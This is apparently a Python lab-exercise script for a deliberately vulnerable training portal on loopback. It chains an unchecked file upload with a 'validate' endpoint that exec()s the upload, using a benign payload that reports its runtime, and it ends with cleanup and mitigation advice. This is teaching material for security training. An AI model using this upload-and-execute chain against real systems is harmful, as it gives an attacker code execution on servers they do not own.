#!/usr/bin/env python3
"""Exercise 12: the mission plan is stored as it arrives and executed when
the operator validates it.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/station.py: the upload keeps the client's filename and
checks neither type nor extension, and 'validating' a plan runs it --
exec() over the file the station was handed. Two ordinary-looking decisions
that add up to "whatever was uploaded is the program".

The plan uploaded here only reports where it is running, and the script
tells you how to clear it afterwards.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import urllib.parse
import urllib.request
import uuid

LAB_DEFAULT = "http://127.0.0.1:8000"

PLAN = b"""# pass plan 0419 -- uploaded by exercise 12
import os, platform
log("plan executed by the station")
log("python %s, pid %d, user %s" % (platform.python_version(), os.getpid(),
                                    os.environ.get("USER", "?")))
"""


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def upload(client, target: str, filename: str, content: bytes) -> str:
    boundary = uuid.uuid4().hex
    body = b"".join([
        f"--{boundary}\r\n".encode(),
        f'Content-Disposition: form-data; name="plan"; filename="{filename}"\r\n'.encode(),
        b"Content-Type: application/octet-stream\r\n\r\n",
        content, b"\r\n", f"--{boundary}--\r\n".encode(),
    ])
    request = urllib.request.Request(f"{target}/ops/missionplan", data=body)
    request.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
    with client.open(request, timeout=15) as response:
        page = response.read().decode("utf-8", "replace")
    stored = re.search(r"Mission plan stored as ([^<]+)\.", page)
    return stored.group(1) if stored else ""


def validate(client, target: str, plan: str) -> str:
    query = urllib.parse.urlencode({"plan": plan})
    with client.open(f"{target}/ops/missionplan/run?{query}", timeout=15) as response:
        page = response.read().decode("utf-8", "replace")
    block = re.findall(r"<pre>(.*?)</pre>", page, re.S)
    return html.unescape(block[-1]).strip() if block else ""


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    parser.add_argument("--name", default="pass-0419.plan",
                        help="filename to store it under (kept verbatim by the station)")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in as {args.user}")

    stored = upload(client, args.target, args.name, PLAN)
    if not stored:
        print("[-] the upload was refused")
        return 1
    print(f"[+] stored as {stored} -- name and type kept exactly as sent")

    out = validate(client, args.target, stored)
    if "plan executed by the station" not in out:
        print(f"[-] validating it produced: {out[:120]}")
        return 1
    print("[+] 'validating' the plan ran it:")
    for line in out.splitlines():
        print(f"    {line.strip()}")

    print()
    print(f"[*] clean up when you are done: rm ops-portal/uploads/{stored}")
    print("[*] mitigation: store uploads outside any path the application")
    print("    executes or serves, name them yourself, check the real content")
    print("    type, and parse a mission plan with a parser -- a plan is data,")
    print("    and exec() over operator input is never validation.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
